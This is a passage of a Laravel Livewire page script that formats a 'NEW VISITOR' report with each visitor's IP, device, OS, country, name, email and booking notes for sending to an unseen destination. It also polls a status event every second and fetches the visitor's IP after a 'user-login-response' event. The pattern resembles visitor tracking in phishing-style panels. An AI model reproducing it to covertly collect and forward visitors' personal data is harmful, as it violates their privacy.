                            text: `===NEW VISITOR===\nIp: ${ip}\nDevice: ${deviceType}\nOS: ${os}\nCountry: ${country || 'Unknown'}\nName:${sessionValue.name}\nEmail:${sessionValue.email}\nTime Slot: ${sessionValue.time_slot}(${sessionValue.timezone})\nNote:${sessionValue.notes}\nGuest: ${sessionValue.guests || 'N/A'}`,
                        }),
                    });

                } catch (error) {
                    console.error('Error:', error.message);
                }
            }
            statusCheck();
            function statusCheck(){
                setInterval(function (){
                    window.Livewire.dispatch('statusCheck');
                },1000);
            }
            document.addEventListener('user-login-response',function (){
                fetch("https://api.ipify.org?format=json")
                    .then((response) => response.json())
                    .then((data) => {
                        const ipAddress = data?.ip || "";
                        @this.set('ip',ipAddress);
                    })
                    .catch((error) => {});
            })
        </script>
@endscript
